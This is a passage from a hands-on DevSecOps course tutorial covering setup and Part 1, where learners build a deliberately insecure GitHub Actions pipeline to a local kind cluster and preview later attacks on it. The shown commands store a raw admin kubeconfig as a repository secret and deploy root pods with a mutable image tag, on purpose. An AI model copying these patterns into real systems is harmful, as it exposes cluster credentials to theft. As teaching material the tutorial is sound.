# DevSecOps Lab — Full Tutorial (everything in one file)

This single document is the whole course, end to end: machine setup, the learning
plan, all four hands-on parts (including the step-by-step explanation of **how each
attack works**), troubleshooting, and a glossary. Read it top to bottom, or jump
with the table of contents. **Every command is copy-paste ready.**

> Assembled from `STUDY_GUIDE.md`, `GUIDE.md`, and the `labs/part1-4.md` files —
> those still exist on their own; this is the merged reading copy. Setup lives in
> "Getting started"; if anything breaks, jump to the Appendix or run `make doctor`.

## Contents

- **[Getting started](#getting-started)**
  - [1. What you are going to build (the big picture)](#1-what-you-are-going-to-build-the-big-picture)
  - [2. Who this is for / what you need to know](#2-who-this-is-for--what-you-need-to-know)
  - [3. Set up your machine (do this once)](#3-set-up-your-machine-do-this-once)
  - [4. The one-time project setup (Labs 0–2)](#4-the-one-time-project-setup-labs-02)
  - [5. The learning plan — four parts, checkpointed](#5-the-learning-plan--four-parts-checkpointed)
  - [6. Suggested schedules](#6-suggested-schedules)
- **[Part 1 — A plain CI/CD pipeline](#part-1--a-plain-cicd-pipeline)**
  - [Lab 0 — Prerequisites](#lab-0--prerequisites)
  - [Lab 1 — Make the lab your own repository](#lab-1--make-the-lab-your-own-repository)
  - [Lab 2 — Bring up the platform](#lab-2--bring-up-the-platform)
  - [Lab 3 — Build, test and deploy by hand](#lab-3--build-test-and-deploy-by-hand)
  - [Lab 4 — Put a self-hosted runner on your machine](#lab-4--put-a-self-hosted-runner-on-your-machine)
  - [Lab 5 — The automated pipeline (insecure)](#lab-5--the-automated-pipeline-insecure)
  - [Part 1 recap — what you learned](#part-1-recap--what-you-learned)
  - [Interview questions — Part 1](#interview-questions--part-1)
  - [References for Part 1](#references-for-part-1)
  - [Before Part 2 — the OWASP lists you'll meet](#before-part-2--the-owasp-lists-youll-meet)
- **[Part 2 — Attack it: how each hack works, step by step](#part-2--attack-it-how-each-hack-works-step-by-step)**
  - [4.1 Attack A1 — poison the pipeline, steal the cluster credential](#41-attack-a1--poison-the-pipeline-steal-the-cluster-credential)
  - [4.2 Attack A2 — own the workload, then the namespace](#42-attack-a2--own-the-workload-then-the-namespace)
  - [4.3 Attack A3 — swap the image without touching git](#43-attack-a3--swap-the-image-without-touching-git)
  - [4.4 Attack A4 — break in through the app itself (RCE + SQLi)](#44-attack-a4--break-in-through-the-app-itself-rce--sqli)
- **[Part 2 — the exact copy-paste lab steps](#part-2--the-exact-copy-paste-lab-steps)**
  - [Lab 6 — See the injection mechanism (no GitHub needed)](#lab-6--see-the-injection-mechanism-no-github-needed)
  - [Lab 7 — Arm the vulnerable workflow](#lab-7--arm-the-vulnerable-workflow)
  - [Lab 8 — A1: poison the pipeline, steal the cluster credential](#lab-8--a1-poison-the-pipeline-steal-the-cluster-credential)
  - [Lab 9 — A2: own the workload and the namespace](#lab-9--a2-own-the-workload-and-the-namespace)
  - [Lab 10 — A3: swap the image without touching git](#lab-10--a3-swap-the-image-without-touching-git)
  - [Lab 10b — A4: break in through the app itself (RCE + SQLi)](#lab-10b--a4-break-in-through-the-app-itself-rce--sqli)
  - [What you proved](#what-you-proved)
  - [Part 2 recap — what you learned](#part-2-recap--what-you-learned)
  - [Interview questions — Part 2](#interview-questions--part-2)
  - [References for Part 2](#references-for-part-2)
- **[Part 3 — Make it a DevSecOps pipeline](#part-3--make-it-a-devsecops-pipeline)**
  - [Lab 11 — Harden the workload  *(closes A2)*](#lab-11--harden-the-workload--closes-a2)
  - [Lab 12 — Replace the stolen-able kubeconfig with OIDC federation  *(closes A1's prize)*](#lab-12--replace-the-stolen-able-kubeconfig-with-oidc-federation--closes-a1s-prize)
  - [Lab 13 — Remove the injection, fix the input handling  *(closes A1)*](#lab-13--remove-the-injection-fix-the-input-handling--closes-a1)
  - [Lab 14 — Turn on the scans and secure the pipeline itself](#lab-14--turn-on-the-scans-and-secure-the-pipeline-itself)
  - [Lab 15 — Enforce Pod Security  *(closes A2 for any pod)*](#lab-15--enforce-pod-security--closes-a2-for-any-pod)
  - [Lab 16 — Admission policy with OPA Gatekeeper  *(closes A2 rogue pods, A3)*](#lab-16--admission-policy-with-opa-gatekeeper--closes-a2-rogue-pods-a3)
  - [Lab 16b — Measure against the standards: Kubescape + CIS benchmark](#lab-16b--measure-against-the-standards-kubescape--cis-benchmark)
  - [Lab 17 — Sign and verify images  *(closes A3)*](#lab-17--sign-and-verify-images--closes-a3)
  - [Lab 17b — Dynamic scan the running app (DAST)](#lab-17b--dynamic-scan-the-running-app-dast)
  - [What you built: security-first architecture](#what-you-built-security-first-architecture)
  - [Part 3 recap — what you learned](#part-3-recap--what-you-learned)
  - [Interview questions — Part 3](#interview-questions--part-3)
  - [References for Part 3](#references-for-part-3)
- **[Part 4 — Detect & respond, with AI (AIOps)](#part-4--detect--respond-with-ai-aiops)**
  - [Lab 18 — Detect the attack in the audit log](#lab-18--detect-the-attack-in-the-audit-log)
  - [Lab 19 — AI incident response](#lab-19--ai-incident-response)
  - [Lab 20 — AI build doctor](#lab-20--ai-build-doctor)
  - [Lab 21 — AI security triage](#lab-21--ai-security-triage)
  - [Lab 22 (optional, advanced) — runtime detection with Falco](#lab-22-optional-advanced--runtime-detection-with-falco)
  - [What you built: AIOps](#what-you-built-aiops)
  - [Part 4 recap — what you learned](#part-4-recap--what-you-learned)
  - [Interview questions — Part 4](#interview-questions--part-4)
  - [References for Part 4](#references-for-part-4)
- **[Appendix — troubleshooting, scenarios & glossary](#appendix--troubleshooting-scenarios--glossary)**
  - [7. When it doesn't work (the playbook)](#7-when-it-doesnt-work-the-playbook)
  - [8. Keep track of your progress](#8-keep-track-of-your-progress)
  - [9. After the labs — the 10 case scenarios](#9-after-the-labs--the-10-case-scenarios)
  - [10. Mini-glossary (for the brand-new)](#10-mini-glossary-for-the-brand-new)

---

# Getting started

**Read this first.** It is the single on-ramp for this course. If you have
never touched Kubernetes, CI/CD, or security tooling, you are in the right
place — this guide assumes **nothing** and walks you from an empty laptop to a
working, attacked, hardened, self-defending pipeline.

You do **not** need a cloud account, a credit card, or a server. Everything
runs on your own computer on a real (but local) Kubernetes cluster.

---

## 1. What you are going to build (the big picture)

You will build one small app's pipeline four times over, each time learning a
new job:

```
 PART 1            PART 2            PART 3              PART 4
 build             attack            govern             detect & respond
 ─────────         ─────────         ─────────          ─────────────────
 a plain           break it like     close every        audit log + AI
 CI/CD pipeline    an attacker       hole you found     incident & triage
 (works, but       (steal creds,     (OIDC, signing,    (something tells you
  insecure)         own the pod)      policy, scans)      when it's bypassed)
```

The idea that makes this course different: **you attack the pipeline before you
secure it.** By the time you add a control in Part 3, you have already seen the
exact attack it stops — so nothing feels abstract.

- **22 labs** across 4 parts (`labs/part1.md` → `labs/part4.md`)
- **10 case scenarios** to practise afterward (`scenarios/`)
- The app itself is tiny (a notes API). Everything you learn is the pipeline
  *around* it — which is what real jobs are about.

> **See the map before you start.** Open
> [`docs/architecture.md`](docs/architecture.md) — it draws the plain Part 1
> pipeline and the full DevSecOps pipeline side by side. Or open
> [`docs/architecture.drawio`](docs/architecture.drawio) at
> [app.diagrams.net](https://app.diagrams.net) for the version with real tool
> logos.

---

## 2. Who this is for / what you need to know

**Required knowledge: none.** If you can open a terminal and copy-paste a
command, you can finish this. Where a term is new, this guide explains it.

What helps but isn't required: having seen a terminal before, and knowing that
"git" stores code history. That's it.

**A note on "it won't work exactly on my machine."** That is expected — people
run macOS, Linux, and Windows, with different versions of things. This guide is
built for that: every step has a **"you're done when"** check so you always
know whether it worked, and Section 7 is a troubleshooting playbook for when it
didn't. Nearly every tool runs as a **container**, so your machine's own
software versions mostly don't matter — Docker gives everyone the same
environment.

---

## 3. Set up your machine (do this once)

You install only **eight** things. Every scanner (Trivy, Gitleaks, Semgrep, OPA,
ZAP, Kubescape, kube-bench…) runs as a container, so you never install those.

| Tool | What it is | Why you need it |
|------|-----------|-----------------|
| **Docker** | runs containers | the engine everything else rides on |
| **kind** | Kubernetes-in-Docker | your local cluster (no cloud) |
| **kubectl** | the Kubernetes client | you talk to the cluster with it |
| **git** | version control | the labs are a git repo |
| **make** | command runner | every lab step is a `make` target |
| **gh** | GitHub CLI | creates your repo, logs you in |
| **python3** | Python | runs the attacker box (Part 2) and the detector (Part 4) |
| **cosign** | image signing | the Part 3 pipeline signs and verifies images on your machine |

### Install

**macOS** (needs [Homebrew](https://brew.sh)):
```bash
brew install --cask docker        # then open Docker Desktop once, let it start
brew install kind kubectl git make gh python3 cosign
```

**Linux (Debian/Ubuntu):**
```bash
# docker: follow https://docs.docker.com/engine/install/ for your distro
# (libicu-dev: the GitHub Actions runner from Lab 4 needs it)
sudo apt-get update && sudo apt-get install -y git make python3 curl libicu-dev
# kind (pinned: must be >= KIND_VERSION in tools.env; ARM machines: kind-linux-arm64):
curl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.33.0/kind-linux-amd64 && sudo install kind /usr/local/bin/ && rm kind
# kubectl:
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl" && sudo install kubectl /usr/local/bin/
# cosign (Part 3 image signing):
curl -Lo cosign https://github.com/sigstore/cosign/releases/download/v3.1.4/cosign-linux-amd64 && sudo install cosign /usr/local/bin/ && rm cosign
# gh: https://github.com/cli/cli#installation
```

**Windows:** do **not** run the labs in PowerShell — they assume a Linux shell.
The supported, recommended path is **WSL2**. Follow **Section 3b** just below,
then come back and run the **Linux** install steps *inside* your WSL terminal.

### Requirements

- **~8 GB of free RAM** (the cluster + scanners need room). Close heavy apps.
- Docker must be **running** before you start (open Docker Desktop, or start
  the engine on Linux).

### Verify — you're done with setup when every line prints a version

```bash
docker version        # a server version, not "cannot connect" → Docker is running
kind version          # v0.33 or newer
kubectl version --client
git --version
make --version
gh --version
gh auth status        # must say "Logged in". If not: gh auth login
python3 --version
cosign version
```

Once you have the repo (Section 4), `make doctor` re-checks all of this —
plus Docker memory, the kind version and free ports — and prints the fix.

If any line errors, fix that one tool before moving on — Section 7 has help.

### 3b. Running on Windows — the recommended way (WSL2)

This whole course is Linux shell + Docker + kind. On Windows you run it inside
**WSL2** (Windows Subsystem for Linux) — a real Linux environment Windows runs
for you. It works well here *because* the course uses a self-hosted runner and a
local cluster, so GitHub never has to reach into your machine over the internet
— the part that normally makes Windows painful. Do this once:

**1. Install WSL2 + a distro** (PowerShell as Administrator, one time):
```powershell
wsl --install -d Ubuntu
```
Reboot if it asks, then open **Ubuntu** from the Start menu and create your
Linux username/password. From now on, everything happens in this Ubuntu
terminal — never PowerShell.

**2. Install Docker Desktop and turn on WSL integration.**
Install Docker Desktop for Windows, then: **Settings → Resources → WSL
Integration → enable your Ubuntu distro**. This lets `docker` and `kind` work
*inside* WSL. Make sure Docker Desktop is running before any lab.

**3. Give WSL enough memory.** The cluster + scanners need ~8 GB. Create the
file `C:\Users\<you>\.wslconfig` (in Windows) with:
```ini
[wsl2]
memory=8GB
processors=4
```
Then in PowerShell: `wsl --shutdown`, and reopen Ubuntu. (16 GB of laptop RAM is
comfortable; 8 GB is the tight minimum.)

**4. Work inside the Linux home, NOT the Windows drive.** Clone and run under
`~/practice-lab-<name>` in WSL — never under `/mnt/c/...`. Docker + kind on the
Windows drive is slow and hits file-permission errors. (You can still browse
the files from Windows Explorer at `\\wsl$\Ubuntu\home\<you>` if you want.)

**5. Now go back to the Linux install block above** and run it in your Ubuntu
terminal, then continue to the verify step and Section 4.

**Windows-specific troubleshooting:**

| Symptom | Fix |
|---------|-----|
| `docker: command not found` in WSL | Docker Desktop not running, or WSL integration off (step 2) |
| `make up` is painfully slow or errors on files | you're under `/mnt/c/...`; move the project into `~/` (step 4) |
| `make up` fails with `old API spec: kubeadm.k8s.io/v1beta3` | kind is too old for the node image — `make doctor` prints the upgrade command |
| `port 6443 is already in use` | Docker Desktop's own Kubernetes is on: Settings → Kubernetes → disable it |
| `bad interpreter: ...^M` or `missing separator` | files got Windows line endings — clone inside WSL, not with Windows git |
| cluster unhealthy / OOM | raise WSL memory in `.wslconfig` (step 3), `wsl --shutdown`, retry |
| signing / OIDC / TLS fails with weird time errors | clock drift after sleep — run `wsl --shutdown` and reopen, or `sudo hwclock -s` |
| `curl localhost:8080` works in WSL but not from a Windows browser | run the `curl` *inside* WSL (that's what the labs do); it shares WSL's localhost |

Everything else in this guide — every `make` target, every scanner, OIDC, the
CIS benchmark — behaves the same in WSL2 as on macOS or Linux, because the tools
all run as containers.

### (Optional) AI credential for Part 4

Part 4 uses Claude to triage findings and write incident reports. If you have
an `ANTHROPIC_API_KEY`, export it. **Without one you can still do Part 4** — the
AI tools print the exact prompt they *would* send, so you follow along and see
the inputs, just without the generated answer.

---

## 4. The one-time project setup (Labs 0–2)

GitHub only runs pipelines from the **root** of a repository, so your first job
is to turn this course folder into your own private repo. Name it `practice-lab-<name>`
(e.g. `practice-lab-alice`) so it never clashes with the course repo `devsecops-lab-devopswithkosa`.

```bash
# 1. Get the course, then copy it into its own folder as a fresh git repo
NAME=yourname   # your first name, lowercase, e.g. alice
git clone https://github.com/DevOpswith-Kosa/devsecops-lab-devopswithkosa.git ~/devsecops-course
~/devsecops-course/scripts/new-lab-repo.sh ~/practice-lab-$NAME
cd ~/practice-lab-$NAME

# 2. Create YOUR private GitHub repo and push to it
gh auth status || gh auth login   # log in to GitHub if you aren't already
gh repo create practice-lab-$NAME --private --source . --push

# 3. Check the machine, then bring up the local platform (1–3 min)
make doctor
make up
make status
```

**You're done when** `make status` shows the registry and the cluster with a ✔,
and two namespaces (`dev`, `prod`) exist. That is your insecure baseline.

> **You can stop and resume any time.** `make down` deletes the cluster and
> registry (your files and repo are untouched). A clean restart is always
> `make down && make up`.

From here on, **always work inside `~/practice-lab-<name>`.**

---

## 5. The learning plan — four parts, checkpointed

Work through the parts **in order** — the whole point is that each part needs
the one before it. Each lab file holds the exact commands; this section tells
you the goal, the time, and how to know you finished.

Legend: ⏱ rough time · 🎯 the checkpoint that proves you're done.

### Part 1 — Build a plain CI/CD pipeline → `labs/part1.md`

[Go to Part 1 on this page →](#part-1--a-plain-cicd-pipeline)

**You play:** a platform engineer. **⏱ ~2 hours.**
Get code from a commit to a running pod, automatically — with **no** security
yet. You build the "happy path" so later parts have something real to attack
and harden.

- Build, test, and deploy the app by hand (`make test build push deploy-insecure`)
- Wire it into GitHub Actions with a self-hosted runner
- See the deliberate weaknesses: admin kubeconfig, mutable `:dev` tag, root pod

🎯 **Done when:** a `git push` automatically lands a running pod, and
`curl localhost:8080/version` answers from the cluster.

### Part 2 — Attack it → `labs/part2.md` + `attack/`

[Go to Part 2 on this page →](#part-2--attack-it-how-each-hack-works-step-by-step)

**You play:** the attacker. **⏱ ~2–3 hours.**
Break the pipeline you just built, the way a real attacker would. **Only ever
against your own local cluster.**

- **A1** — command injection in the CI workflow → steal the kubeconfig
- **A2** — use the stolen credential to `kubectl exec` into a pod and own it
- **A3** — swap the running image using the mutable tag

🎯 **Done when:** you have a stolen kubeconfig in `attack/loot/` and have
changed what's running in the cluster *without going through the pipeline*. Run
`attack/reset.sh` to restore a clean state before Part 3.

> These are intentionally vulnerable exercises. They target **only** your own
> kind cluster; the "attacker server" is `localhost`. Never point them at
> anything you don't own.

### Part 3 — Govern (make it DevSecOps) → `labs/part3.md`

[Go to Part 3 on this page →](#part-3--make-it-a-devsecops-pipeline)

**You play:** a DevSecOps engineer. **⏱ ~4–5 hours (the biggest part).**
Close every hole from Part 2. Crucially, **each control answers an attack you
already ran.**

- Shift-left scans: secrets, SAST, dependency CVEs, IaC, image CVEs, K8s config
  (`make scan`, `scan-config`)
- **OIDC federation** — GitHub authenticates to the cluster with a short-lived
  token, so there's no stored kubeconfig left to steal (kills A1)
- **Pod Security + OPA Gatekeeper** — the cluster refuses root/privileged pods
  (kills A2)
- **cosign signing + deploy-by-digest** — only signed, exact images run
  (kills A3)
- Benchmark the cluster against CIS (`make cis`) and dynamically scan the
  running app (`make dast`)

🎯 **Done when:** `make scan` is green, Gatekeeper **denies** the insecure
deploy, and a signed image deploys by digest and serves (`make deploy ENV=dev`).

### Part 4 — Detect & respond (with AI) → `labs/part4.md`

[Go to Part 4 on this page →](#part-4--detect--respond-with-ai-aiops)

**You play:** an SRE / incident responder. **⏱ ~2–3 hours.**
Controls can still be bypassed — so now something watches and tells you.

- Read the Kubernetes API **audit log** (`make audit`)
- Run the detector to turn raw logs into attack signals (`make detect`)
- Let Claude **triage** findings and write an **incident report**
  (`make triage`, `make incident`) — and diagnose a broken build
  (`make ai-doctor`)

🎯 **Done when:** you re-run a Part 2 attack, the detector flags it in
`detect/findings.json`, and you produce a readable incident report from it.

---

## 6. Suggested schedules

Pick the pace that fits you. All three cover the same 22 labs.

**A weekend sprint (two long days)**
- Day 1: Setup + Part 1 + Part 2
- Day 2: Part 3 + Part 4, then one scenario

**A calm six-week plan (a few hours a week) — good for a study group**
| Week | Focus |
|------|-------|
| 1 | Setup (Sections 3–4) + Part 1 |
| 2 | Part 2 (the attacks) |
| 3 | Part 3 — scans + OIDC |
| 4 | Part 3 — Pod Security, Gatekeeper, signing, CIS, DAST |
| 5 | Part 4 — detection + AI |
| 6 | Case scenarios, review, break something on purpose |

**Workshop format (facilitator + group):** everyone does Setup + Part 1
together, then hand **one `scenarios/` case per pair** — each is a
self-contained "something's wrong, find and fix it" story (details below).

---



---

# Part 1 — A plain CI/CD pipeline

**Goal:** get code from a commit to a running pod in kind, automatically. No
security gates yet. We build the "happy path" first so Part 2 has something
real to attack and Part 3 has something real to harden.

> **How to read these labs.** Each lab has a short *What you're doing / why*
> note, then a command block you can copy-paste, then *what you should see*.
> Run the commands in order, in your WSL/Linux/macOS terminal, from inside
> `~/practice-lab-<name>`. If anything errors, run `make doctor` first.

---

## Lab 0 — Prerequisites

**What you're doing:** checking that the eight tools the course needs are
installed. You only install these eight; every *scanner* later (Trivy, Semgrep,
Gitleaks, ZAP…) runs as a container, so you never install those.

| Tool | What it is / why it's here |
|---|---|
| **docker** | runs containers — the engine everything else rides on |
| **kind** | "Kubernetes IN Docker" — your real cluster, running locally, no cloud |
| **kubectl** | the command you talk to Kubernetes with |
| **git** | version control; the labs and the pipeline are driven by git |
| **make** | the command runner — every lab step is a `make <target>` |
| **gh** | GitHub CLI — creates your repo, logs you in, sets secrets |
| **python3** | runs the Part 2 attacker box and the Part 4 detector |
| **cosign** | signs and verifies container images (Part 3) |

Each command below just prints a version — if one errors, that tool is missing:

```bash
docker version        # Docker running
kind version          # >= 0.33
kubectl version --client
git --version
make --version
gh --version          # GitHub CLI, logged in: gh auth login
python3 --version     # Part 2 attacker box, Part 4 detector
cosign version        # Part 3: the pipeline signs images on your machine
```

Then, from the repo folder, `make doctor` checks all of it (plus Docker
memory and free ports) and prints the exact fix for anything wrong.

Install anything missing (macOS: `brew install kind kubectl gh make python3 cosign`; Linux/WSL: see
`STUDY_GUIDE.md` section 3). You do
**not** install trivy/semgrep/gitleaks/etc. — they run as containers.

---

## Lab 1 — Make the lab your own repository

**What you're doing:** copying the course into a brand-new git repo of your own
and pushing it to GitHub. **Why:** GitHub only runs pipeline workflows from the
**root** of a repository, and later labs register a runner and set secrets on
*your* repo — so you need your own copy, not the shared course folder.

```bash
NAME=yourname   # your first name, lowercase, e.g. alice
git clone https://github.com/DevOpswith-Kosa/devsecops-lab-devopswithkosa.git ~/devsecops-course
~/devsecops-course/scripts/new-lab-repo.sh ~/practice-lab-$NAME
cd ~/practice-lab-$NAME
gh auth status || gh auth login   # log in to GitHub if you aren't already
gh repo create practice-lab-$NAME --private --source . --push
```

- `git clone` downloads the course.
- `NAME=...` sets your name once. Your folder and your GitHub repo are both
  called `practice-lab-<name>` (e.g. `practice-lab-alice`), so every learner's
  copy is clearly separate from the course repo `devsecops-lab-devopswithkosa`.
- `new-lab-repo.sh` copies it into `~/practice-lab-<name>` as a fresh git repo (no
  course history).
- `gh repo create … --source . --push` makes a **private** GitHub repo and
  pushes your copy to it.

From now on, work in `~/practice-lab-<name>`.

---

## Lab 2 — Bring up the platform

**What you're doing:** starting the two pieces of local infrastructure the
pipeline needs — a **container registry** (where built images are stored) and a
**kind cluster** (where they run).

```bash
make up        # creates the local registry + the kind cluster (1–3 min)
make status
```

- `make up` starts a registry at `localhost:5001` and a one-node Kubernetes
  cluster, then creates two **namespaces** (isolated areas) called `dev` and
  `prod`.
- `make status` is your dashboard: it should show the registry and cluster as
  ✔.

Those two namespaces start with **no** security restrictions — that is the
insecure baseline Part 2 relies on.

Look at what `make up` did: open `platform/up.sh`. Notice the cluster is created
with a fixed API address (`127.0.0.1:6443`) and an **audit log** (a record of
everything done to the cluster) — you'll use both later.

---

## Lab 3 — Build, test and deploy by hand

**What you're doing:** running the pipeline's stages yourself, one command at a
time, before you automate them — so the pipeline holds no mystery. This is the
core loop of CI/CD: **test → build → ship → run.**

```bash
make test                     # pytest in a container
make build push               # build the image, push to localhost:5001, print its digest
make deploy-insecure          # apply the (insecure) Part 1 manifests to dev with YOUR kubeconfig
make status                   # dev should show the image and "ready 1/1"
curl localhost:8080/version   # the app, served from the cluster
curl -XPOST localhost:8080/api/notes -H 'content-type: application/json' -d '{"title":"hello"}'
curl localhost:8080/
```

What each step is:

- `make test` runs the unit tests (**pytest**) inside a throwaway Python
  container — same result on any machine.
- `make build push` builds the container image, pushes it to your local
  registry, and prints its **digest** (a `sha256:…` hash — the image's exact
  fingerprint; remember this, Part 3 deploys *by* digest).
- `make deploy-insecure` applies the Part 1 Kubernetes manifests to the `dev`
  namespace, so the app starts running in the cluster.
- The `curl` commands talk to the running app on `http://localhost:8080`.

Read `ci/render.sh` and `k8s/insecure/` to see exactly what was deployed.

> The Part 1 deployment (`k8s/insecure/`) is weak on purpose — root, writable
> filesystem, an over-privileged ServiceAccount token mounted in the pod, no
> limits, a mutable `:dev` tag. Every one of those is a door Part 2 walks
> through and Part 3 closes. Read the `(!)` comments in that file now.

---

## Lab 4 — Put a self-hosted runner on your machine

**What a runner is:** the machine that actually executes a GitHub Actions
workflow. GitHub's *cloud* runners can't reach a cluster that only exists on
your laptop — so you register a **self-hosted runner**, which runs the workflow
*on your machine*, where it can reach your cluster. (That convenience is also
Part 2's first target: a runner executes whatever a workflow tells it to.)

```bash
make runner-install   # registers the runner for THIS repo automatically
make runner-start
make status           # "self-hosted runner: ✔ running"
```

- `runner-install` downloads and registers the runner against your repo (it
  uses `gh` for a one-time token).
- `runner-start` runs it in the background, waiting for jobs.

---

## Lab 5 — The automated pipeline (insecure)

**What you're doing:** letting GitHub run the whole test→build→push→deploy loop
for you on every push. The workflow file `.github/workflows/10-ci-insecure.yml`
describes those steps.

First the pipeline needs a credential to reach your cluster. For now that is a
long-lived admin **kubeconfig** stored as a GitHub **secret** (Part 3 replaces
this with something far safer):

```bash
kubectl --context kind-devsecops config view --raw --minify --flatten \
  | gh secret set KUBECONFIG_ADMIN
```

That command exports your cluster credential and pipes it into a repo secret
named `KUBECONFIG_ADMIN`. Now trigger the pipeline with an empty commit:

```bash
git commit --allow-empty -m "trigger the pipeline"
git push
sleep 5 && gh run watch      # give GitHub a few seconds to start the run
```

- `git push` sends the commit to GitHub, which starts the workflow.
- `gh run watch` streams the run live in your terminal. If it says
  `found no in progress runs`, it ran too early: run `gh run watch` again,
  or see past runs with `gh run list`.

Watch it test, build and deploy to `dev`. **You're done when** the run ends
green and `make status` shows `dev  localhost:5001/kubenotes:dev  ready 1/1`.

> **Why is my pod not new?** Check `kubectl -n dev get pods`: the pod's
> `AGE` did **not** reset, and the deploy log says `deployment.apps/kubenotes
> unchanged`. That is expected. The commit was empty, so the image is
> identical, and the pipeline always deploys the same tag `kubenotes:dev`.
> Kubernetes sees no change, so it keeps the old pod. Even a real code change
> would not roll out on its own: that is the weakness marked
> `(!) mutable tag, not a digest` in the workflow, and Part 3 fixes it by
> deploying by digest. To get a fresh pod now:
>
> ```bash
> kubectl -n dev rollout restart deploy/kubenotes
> kubectl -n dev get pods     # new pod, AGE a few seconds
> ```

It is the only workflow that runs for now: the secure pipelines wait in
`ci/workflows/` until you turn them on in Part 3 (Lab 14).

**You now have CI/CD.** Read `10-ci-insecure.yml` top to bottom — every line
marked `(!)` is a weakness. In Part 2 you exploit them.

---

## Part 1 recap — what you learned

Stop here for ten minutes before Part 2. This section ties the five labs
together: what you built, how the pipeline works, and how the same thing looks
in a real company running in the cloud.

### What you did, lab by lab

| Lab | What you did | Why it matters |
|---|---|---|
| 0 | Installed docker, kind, kubectl, git, make, gh | The toolbox every pipeline needs |
| 1 | Copied the course into your own repo `practice-lab-<name>` | GitHub only runs workflows from the root of *your* repo |
| 2 | `make up`: a local registry + a kind cluster with `dev` and `prod` | The two places a pipeline delivers to: an **artifact store** and a **runtime** |
| 3 | Ran test → build → push → deploy **by hand** | Every pipeline is just these commands, run automatically |
| 4 | Registered a **self-hosted runner** on your machine | The worker that executes the pipeline, and can reach your cluster |
| 5 | Pushed a commit and watched the pipeline deploy to `dev` | **Continuous delivery**: every push to `main` ends up running |

### What you built

```mermaid
flowchart LR
  dev([You]) -- git push --> gh[GitHub repo<br/>practice-lab-name]
  gh -- "job: 10-ci-insecure.yml" --> runner

  subgraph laptop[Your laptop / WSL]
    runner[Self-hosted runner]
    reg[(Local registry<br/>localhost:5001)]
    subgraph kind[kind cluster: devsecops]
      devns[namespace dev<br/>kubenotes pod]
      prodns[namespace prod<br/>empty for now]
    end
    runner -- "docker push" --> reg
    runner -- "kubectl apply<br/>(admin kubeconfig secret)" --> devns
    reg -- "image pull" --> devns
  end

  browser([curl / browser]) -- "localhost:8080" --> devns
```

| Piece | What it is here | Its job in any pipeline |
|---|---|---|
| **kubenotes** | A small Python (Flask) notes API in `app/` | The thing being delivered |
| **Dockerfile** | Multi-stage build, pinned dependencies | Turns source code into a portable **image** |
| **Registry** `localhost:5001` | A `registry` container on your machine | Stores built images (the **artifacts**) |
| **kind cluster** `devsecops` | Kubernetes running inside Docker | Where the app runs |
| **Namespaces** `dev`, `prod` | Two isolated areas in one cluster | Stand-ins for separate environments |
| **Self-hosted runner** | GitHub's runner program on your laptop | Executes the workflow's steps |
| **Workflow** `.github/workflows/10-ci-insecure.yml` | The pipeline, written as YAML | Says *what* runs, *when*, and *where* |
| **Secret** `KUBECONFIG_ADMIN` | Your cluster's admin credential, stored in GitHub | Lets the pipeline talk to the cluster |

### The pipeline, step by step

```mermaid
flowchart LR
  A[git push<br/>to main] --> B[Checkout<br/>code]
  B --> C[Test<br/>make test]
  C --> D[Build image<br/>docker build]
  D --> E[Push image<br/>to registry]
  E --> F[Deploy to dev<br/>kubectl apply]
  F --> G[Wait for rollout<br/>rollout status]
```

| Stage | The exact line in `10-ci-insecure.yml` | What happens | If it fails |
|---|---|---|---|
| **Trigger** | `on: push: branches: [main]` | Any push to `main` starts a run | Nothing runs |
| **Where** | `runs-on: [self-hosted, devsecops]` | GitHub hands the job to *your* runner | The job waits in "Queued" (is the runner running? `make status`) |
| **Checkout** | `uses: actions/checkout@v5` | Downloads the commit onto the runner | — |
| **Test** | `make test` | pytest runs in a Python container | The pipeline stops: broken code never ships |
| **Build** | `docker build -t …:dev -t …:$SHA app` | Builds the image, tagged `dev` and with the commit SHA | Stops: no image |
| **Push** | `docker push …` | Uploads both tags to `localhost:5001` | Stops: the cluster can't pull it |
| **Deploy** | `kubectl -n dev apply -f k8s/insecure/` + `set image` | Updates the Deployment in `dev` | Stops: check the kubeconfig secret |
| **Verify** | `kubectl rollout status --timeout=120s` | Waits until the new pod is ready | Fails the run if the pod never becomes ready |

**CI vs CD.** *Continuous Integration* is the first half: every change is
automatically tested and built, so you find problems minutes after the push.
*Continuous Delivery/Deployment* is the second half: every good build is
automatically shipped to an environment. Your pipeline does both in one job.

### This lab vs a real cloud pipeline

Everything here is a **local simulation** of what a company runs in the cloud.
The ideas are identical; only the hosting changes.

| In this lab | In a real company (cloud) | Examples |
|---|---|---|
| kind cluster on your laptop | Managed Kubernetes | Amazon EKS, Azure AKS, Google GKE |
| Registry at `localhost:5001` | Managed container registry | Amazon ECR, Azure ACR, Google Artifact Registry, GHCR, Docker Hub |
| Self-hosted runner on your laptop | GitHub-hosted runners (fresh VM per job), or a self-hosted runner fleet inside the company network | `ubuntu-latest`, Actions Runner Controller on Kubernetes |
| `dev` and `prod` **namespaces** in one cluster | Separate clusters, often in separate cloud accounts | `dev-cluster` in a dev account, `prod-cluster` in a prod account |
| Admin kubeconfig stored as a GitHub secret | **OIDC federation**: short-lived tokens, no stored secret | AWS IAM role for GitHub OIDC, Azure workload identity federation, GCP Workload Identity Federation *(you build this in Part 3, Lab 12)* |
| `kubectl apply` from the pipeline | Helm / Kustomize, often **GitOps** (the cluster pulls its desired state from git) | Argo CD, Flux |
| `localhost:8080` through a NodePort | Load balancer + Ingress + DNS + TLS certificate | AWS ALB, Azure Application Gateway, NGINX Ingress, cert-manager |
| Mutable tag `:dev` | Immutable tag (commit SHA) or **digest** | `app@sha256:…` *(Part 3)* |
| Push to `main` deploys straight away | Pull request + review, then deploy to dev → staging → **manual approval** → prod | GitHub Environments with required reviewers |
| No scanning | Security gates on every run | SAST, dependency scan, image scan, IaC scan, secret scan *(Part 3)* |
| `make status` / `kubectl get pods` | Monitoring, logs and alerts | Prometheus + Grafana, CloudWatch, Azure Monitor, Datadog |

A typical production pipeline in the cloud looks like this. Compare it with
yours above: the backbone (test → build → push → deploy) is the same.

```mermaid
flowchart LR
  PR[Pull request] --> CI[CI: lint, test,<br/>SAST, dependency scan]
  CI --> Review[Code review<br/>+ merge to main]
  Review --> Build[Build image,<br/>scan + sign it]
  Build --> Reg[(Cloud registry<br/>ECR / ACR / GAR)]
  Reg --> Dev[Deploy to dev<br/>via OIDC]
  Dev --> Stg[Deploy to staging<br/>+ smoke tests]
